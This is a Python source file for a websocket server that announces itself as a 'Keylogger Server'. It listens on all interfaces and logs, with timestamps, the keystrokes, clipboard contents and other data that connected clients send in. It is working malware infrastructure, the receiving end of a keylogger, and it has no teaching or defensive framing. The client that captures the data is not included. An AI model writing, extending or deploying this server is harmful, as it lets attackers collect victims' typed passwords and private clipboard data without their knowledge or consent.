import asyncio
import websockets
import json
import os
from datetime import datetime

# Configuration
HOST = "0.0.0.0"  # Listen on all available interfaces
PORT = int(os.environ.get("PORT", 8765))

async def handle_client(websocket, path=None):
  
    client_address = websocket.remote_address
    print(f"[*] New connection established from {client_address}")
    
    try:
        async for message in websocket:
            try:
                data = json.loads(message)
                timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                
                msg_type = data.get("type", "unknown")
                content = data.get("data", "")
                
                if msg_type == "keystrokes":
                    print(f"[{timestamp}] [KEYS] {client_address}: {content}", flush=True)
                    await websocket.send(json.dumps({"status": "ACK", "type": "keystrokes"}))
                elif msg_type == "clipboard":
                    print(f"[{timestamp}] [CLIP] {client_address}: {content}", flush=True)
                    await websocket.send(json.dumps({"status": "ACK", "type": "clipboard"}))
                else:
                    print(f"[{timestamp}] [DATA] {client_address}: {content}", flush=True)
                    await websocket.send(json.dumps({"status": "ACK", "type": "data"}))
                    
            except json.JSONDecodeError:
                print(f"[-] Received non-JSON message from {client_address}: {message}")
                
    except websockets.exceptions.ConnectionClosed:
        print(f"[*] Connection closed by {client_address}")
    except Exception as e:
        print(f"[-] Error handling client {client_address}: {e}")

async def main():
    print(f"[*] Starting Keylogger Server on {HOST}:{PORT}...")
    print("[*] Waiting for clients to connect...")
    
    async with websockets.serve(handle_client, HOST, PORT):
        await asyncio.Future()  # Run forever

if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print("\n[*] Server shutting down.")
